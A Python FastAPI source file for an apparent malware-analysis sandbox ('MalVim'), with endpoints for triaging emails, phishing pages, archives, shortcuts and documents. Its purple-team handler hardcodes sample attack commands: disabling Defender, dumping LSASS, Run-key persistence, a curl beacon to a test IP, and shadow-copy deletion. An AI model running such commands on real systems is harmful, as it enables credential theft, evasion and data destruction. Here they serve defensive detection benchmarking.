"""MalVim Phase 19 Complex Threat Analysis API Endpoints.

Dedicated REST endpoints for on-demand static forensic analysis of:
- Email files (.eml, .msg)
- Phishing landing pages, Quishing QR lures & HTML smuggling
- Encrypted archives & disk containers (.zip, .7z, .rar, .tar, .iso, .vhd)
- MS-SHLLINK shortcuts (.lnk)
- Weaponized documents (.docx, .docm, .pdf, .rtf, .hta, .js, .vbs)
"""

from __future__ import annotations

import logging
from typing import Any

from fastapi import APIRouter, Depends, File, Form, HTTPException, Request, UploadFile, status
from pydantic import BaseModel

from ..core.auth import require_analyst
from ..core.upload import read_bounded_request_body, read_bounded_upload, sanitize_upload_filename

from ..analysis.archive_extractor import (
    ArchiveExtractor,
    ArchiveInspectionResult,
    inspect_archive,
)
from ..analysis.document_triager import triage_document
from ..analysis.email_parser import parse_email_bytes
from ..analysis.lnk_parser import parse_lnk_bytes
from ..analysis.phishing import compute_favicon_hashes, scan_landing_page

logger = logging.getLogger("malvim.api.analysis")

router = APIRouter(
    prefix="/analysis",
    tags=["Complex Analysis"],
    dependencies=[Depends(require_analyst)],
)


class PhishingScanRequest(BaseModel):
    html_content: str
    target_url: str = ""
    headers_text: str = ""
    favicon_b64: str = ""


@router.post("/email", status_code=status.HTTP_200_OK)
async def analyze_email_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
) -> dict[str, Any]:
    """Parse and triage RFC 822 / MIME (.eml) or Outlook (.msg) email files."""
    if file:
        content = await read_bounded_upload(file, label="Email payload")
        filename = sanitize_upload_filename(file.filename, default="sample.eml")
    else:
        content = await read_bounded_request_body(request, label="Email payload")
        filename = sanitize_upload_filename(request.headers.get("x-filename"), default="sample.eml")

    if not content:
        raise HTTPException(status_code=400, detail="Empty email payload provided")

    try:
        res = parse_email_bytes(content, filename=filename)
        return res.to_dict()
    except Exception as exc:
        logger.warning("Email parsing error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Failed to parse email: {exc}")


@router.post("/phishing/scan", status_code=status.HTTP_200_OK)
async def scan_phishing_endpoint(
    request: Request,
) -> dict[str, Any]:
    """Scan HTML landing page for phishing forms, redirect chains, HTML smuggling, and QR codes."""
    import base64
    import json

    html_content = ""
    t_url = ""
    h_text = ""
    fav_bytes = None

    content_type = request.headers.get("content-type", "").lower()

    if "application/json" in content_type:
        try:
            data = await request.json()
            html_content = data.get("html_content", "")
            t_url = data.get("target_url", "")
            h_text = data.get("headers_text", "")
            fav_b64 = data.get("favicon_b64", "")
            if fav_b64:
                try:
                    fav_bytes = base64.b64decode(fav_b64)
                except Exception:
                    pass
        except Exception:
            pass
    elif "multipart/form-data" in content_type or "application/x-www-form-urlencoded" in content_type:
        form = await request.form()
        t_url = str(form.get("target_url", ""))
        h_text = str(form.get("headers_text", ""))
        file_obj = form.get("file")
        if file_obj and hasattr(file_obj, "read"):
            f_bytes = await read_bounded_upload(file_obj, label="Phishing HTML upload")
            html_content = f_bytes.decode("utf-8", errors="replace")
        else:
            html_content = str(form.get("html_content", ""))
    else:
        body = await read_bounded_request_body(request, label="Phishing scan payload")
        body_str = body.decode("utf-8", errors="replace").strip()
        if body_str.startswith("{") and body_str.endswith("}"):
            try:
                data = json.loads(body_str)
                html_content = data.get("html_content", "")
                t_url = data.get("target_url", "")
                h_text = data.get("headers_text", "")
            except Exception:
                html_content = body_str
        else:
            html_content = body_str
        t_url = t_url or request.headers.get("x-target-url", "")
        h_text = h_text or request.headers.get("x-headers-text", "")

    if not html_content:
        raise HTTPException(status_code=400, detail="Empty HTML content provided for phishing scan")

    try:
        res = scan_landing_page(
            html_content,
            headers_text=h_text,
            target_url=t_url,
            favicon_bytes=fav_bytes,
        )
        return res.to_dict()
    except Exception as exc:
        logger.warning("Phishing scanning error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Phishing analysis failed: {exc}")


@router.post("/archive/unpack", status_code=status.HTTP_200_OK)
async def unpack_archive_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
    passwords: str = Form(""),
) -> dict[str, Any]:
    """Unpack archive (.zip, .7z, .rar, .tar, .cab) or container (.iso, .vhd) with password brute-forcing."""
    if file:
        content = await read_bounded_upload(file, label="Archive payload")
        filename = sanitize_upload_filename(file.filename, default="sample.zip")
    else:
        content = await read_bounded_request_body(request, label="Archive payload")
        filename = sanitize_upload_filename(request.headers.get("x-filename"), default="sample.zip")
        passwords = request.headers.get("x-passwords", passwords)

    if not content:
        raise HTTPException(status_code=400, detail="Empty archive payload provided")

    extra_pwds = [p.strip() for p in passwords.split(",") if p.strip()] if passwords else []

    try:
        res = ArchiveExtractor.unpack(content, filename=filename, extra_passwords=extra_pwds)
        return res.to_dict()
    except Exception as exc:
        logger.warning("Archive unpacking error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Archive extraction failed: {exc}")


@router.post("/inspect_archive", status_code=status.HTTP_200_OK)
async def inspect_archive_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
    password: str = Form("infected"),
) -> dict[str, Any]:
    """Pre-flight inspection of archive contents, encryption status, and payload candidate."""
    if file:
        content = await read_bounded_upload(file, label="Archive inspection payload")
        filename = sanitize_upload_filename(file.filename, default="sample.zip")
    else:
        content = await read_bounded_request_body(request, label="Archive inspection payload")
        filename = sanitize_upload_filename(request.headers.get("x-filename"), default="sample.zip")
        password = request.headers.get("x-password", password)

    if not content:
        raise HTTPException(status_code=400, detail="Empty archive payload provided")

    try:
        res = inspect_archive(content, filename=filename, password=password)
        return res.to_dict()
    except ValueError as val_err:
        raise HTTPException(status_code=400, detail=str(val_err))
    except Exception as exc:
        logger.warning("Archive inspection error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Archive inspection failed: {exc}")


@router.post("/lnk", status_code=status.HTTP_200_OK)
async def analyze_lnk_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
) -> dict[str, Any]:
    """Parse MS-SHLLINK Windows shortcut (.lnk) binary file."""
    if file:
        content = await read_bounded_upload(file, label="LNK payload")
    else:
        content = await read_bounded_request_body(request, label="LNK payload")

    if not content:
        raise HTTPException(status_code=400, detail="Empty LNK payload provided")

    try:
        res = parse_lnk_bytes(content)
        return res.to_dict()
    except ValueError as val_err:
        raise HTTPException(status_code=400, detail=str(val_err))
    except Exception as exc:
        logger.warning("LNK parsing error: %s", exc)
        raise HTTPException(status_code=500, detail=f"LNK parsing failed: {exc}")


@router.post("/document", status_code=status.HTTP_200_OK)
async def analyze_document_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
) -> dict[str, Any]:
    """Triage weaponized Office documents, RTF exploits, PDF triggers, or active scripts."""
    if file:
        content = await read_bounded_upload(file, label="Document payload")
        filename = sanitize_upload_filename(file.filename, default="sample.doc")
    else:
        content = await read_bounded_request_body(request, label="Document payload")
        filename = sanitize_upload_filename(request.headers.get("x-filename"), default="sample.doc")

    if not content:
        raise HTTPException(status_code=400, detail="Empty document payload provided")

    try:
        res = triage_document(content, filename=filename)
        return res.to_dict()
    except Exception as exc:
        logger.warning("Document triage error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Document analysis failed: {exc}")


class DifferentialAnalysisRequest(BaseModel):
    session_a_id: str
    session_b_id: str


@router.post("/differential", status_code=status.HTTP_200_OK)
async def compare_sessions_differential(
    payload: DifferentialAnalysisRequest,
) -> dict[str, Any]:
    """Execute side-by-side behavioral matrix diff and evasion analysis between two sessions."""
    from ..analysis.differential import DifferentialAnalyzer
    from .sessions import get_manager
    try:
        rep = DifferentialAnalyzer.compare_sessions(
            payload.session_a_id,
            payload.session_b_id,
            manager=get_manager(),
        )
        return rep.to_dict()
    except Exception as exc:
        logger.exception("Differential analysis error: %s", exc)
        raise HTTPException(status_code=500, detail=f"Differential analysis failed: {exc}")


purple_router = APIRouter(
    prefix="/purple_team",
    tags=["Purple Team"],
    dependencies=[Depends(require_analyst)],
)


@purple_router.get("/catalog", status_code=status.HTTP_200_OK)
@router.get("/purple_team/catalog", status_code=status.HTTP_200_OK)
async def get_purple_team_catalog() -> list[dict[str, Any]]:
    """Return the complete catalog of Atomic Red Team MITRE ATT&CK benchmark techniques."""
    from ..analysis.purple_team import PurpleTeamRunner
    runner = PurpleTeamRunner()
    return [t.to_dict() for t in runner.get_catalog()]


@purple_router.get("/sessions", status_code=status.HTTP_200_OK)
@router.get("/purple_team/sessions", status_code=status.HTTP_200_OK)
async def get_purple_team_available_sessions() -> list[dict[str, Any]]:
    """Return list of active and historical sessions available for purple-team evaluation."""
    from .sessions import get_manager
    from ..db.vault import ThreatVault

    available: list[dict[str, Any]] = []

    try:
        manager = get_manager()
        for s in manager.list_sessions():
            available.append({
                "session_id": s.session_id,
                "sample_name": getattr(s, "sample_name", None) or "live_detonation",
                "source": "live",
            })
    except Exception:
        pass

    try:
        vault = ThreatVault.get_instance()
        vault_entries, _ = vault.list_entries(limit=15)
        for v in vault_entries:
            if v.session_id not in [x["session_id"] for x in available]:
                available.append({
                    "session_id": v.session_id,
                    "sample_name": v.sample_name or "vault_sample.bin",
                    "source": "vault",
                })
    except Exception as exc:
        logger.debug("Failed loading vault sessions for purple team: %s", exc)

    available.append({
        "session_id": "reference_apt29",
        "sample_name": "APT29 CozyBear Adversarial Reference",
        "source": "reference",
    })
    return available


class PurpleTeamBenchmarkRequest(BaseModel):
    session_id: str
    executed_techniques: list[str] | None = None


@purple_router.post("/benchmark", status_code=status.HTTP_200_OK)
@router.post("/purple_team/benchmark", status_code=status.HTTP_200_OK)
async def run_purple_team_benchmark(payload: PurpleTeamBenchmarkRequest) -> dict[str, Any]:
    """Execute or evaluate purple-team adversarial benchmark for a session."""
    from ..analysis.purple_team import PurpleTeamRunner
    from .sessions import get_manager

    manager = get_manager()
    session = manager.get_session(payload.session_id)
    events: list[dict[str, Any]] = []

    if session:
        events = [ev.to_dict() for ev in session.get_events()]
    else:
        try:
            from pathlib import Path
            import json
            from ..core.config import settings
            from ..db.vault import ThreatVault
            vault = ThreatVault.get_instance()
            entry = vault.get_entry(payload.session_id, include_bundle=True)
            if entry and isinstance(entry.full_bundle, dict) and entry.full_bundle.get("events"):
                events = list(entry.full_bundle["events"])
                for sink in entry.full_bundle.get("network_sinks") or []:
                    if isinstance(sink, dict):
                        events.append({"category": "network", "action": "sink", "target": sink})
            else:
                rep_file = Path(settings.SESSIONS_DIR) / payload.session_id / "report.json"
                if rep_file.exists():
                    rep = json.loads(rep_file.read_text(encoding="utf-8"))
                    events = list(rep.get("events") or [])
                    for sink in rep.get("network_sinks") or []:
                        if isinstance(sink, dict):
                            events.append({"category": "network", "action": "sink", "target": sink})
            if not events and payload.session_id in ("reference_apt29", "demo", "current_session"):
                events = [
                    {"category": "process", "target": {"command_line": "powershell.exe -ExecutionPolicy Bypass -NoProfile -enc aQBlAHgA"}},
                    {"category": "process", "target": {"command_line": "systeminfo && hostname"}},
                    {"category": "process", "target": {"command_line": "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $true"}},
                    {"category": "process", "target": {"command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 652 C:\\temp\\lsass.dmp full"}},
                    {"category": "registry", "target": {"key": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "command_line": "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MalVimTest /t REG_SZ /d C:\\test.exe /f"}},
                    {"category": "network", "target": {"command_line": "curl -s -X POST http://198.51.100.23:4444/beacon -d status=active", "ip": "198.51.100.23", "port": 4444}},
                    {"category": "process", "target": {"command_line": "vssadmin.exe delete shadows /all /quiet"}},
                    {"category": "process", "target": {"command_line": "rundll32.exe inject.dll,StartDll PAGE_EXECUTE_READWRITE"}},
                ]
        except Exception as exc:
            logger.debug("Failed loading session %s for purple team: %s", payload.session_id, exc)

    runner = PurpleTeamRunner()
    report = runner.run_benchmark(
        session_id=payload.session_id,
        events=events,
        executed_techniques=payload.executed_techniques,
    )
    return report.to_dict()


botnet_router = APIRouter(
    prefix="/botnet",
    tags=["IoT Botnet"],
    dependencies=[Depends(require_analyst)],
)


@botnet_router.get("/dictionary", status_code=status.HTTP_200_OK)
@router.get("/botnet/dictionary", status_code=status.HTTP_200_OK)
async def get_botnet_credential_dictionary() -> dict[str, Any]:
    """Return top 25 default Mirai & Gafgyt IoT credential dictionary entries."""
    from ..network.botnet_harness import MIRAI_DEFAULT_CREDENTIALS

    return {
        "count": len(MIRAI_DEFAULT_CREDENTIALS),
        "total_credentials": len(MIRAI_DEFAULT_CREDENTIALS),
        "dictionary": [
            {"rank": idx + 1, "username": u, "password": p}
            for idx, (u, p) in enumerate(MIRAI_DEFAULT_CREDENTIALS)
        ],
    }


@router.post("/triage_elf", status_code=status.HTTP_200_OK)
async def triage_elf_endpoint(
    request: Request,
    file: UploadFile | None = File(None),
) -> dict[str, Any]:
    """Parse ELF headers and return detected machine, bitness, endianness, and QEMU recommendations."""
    from ..analysis.multiarch import parse_elf_architecture

    if file:
        content = await read_bounded_upload(file, label="ELF payload")
    else:
        content = await read_bounded_request_body(request, label="ELF payload")

    if not content:
        raise HTTPException(status_code=400, detail="Empty binary payload provided")

    arch_info = parse_elf_architecture(content)
    return arch_info.to_dict()



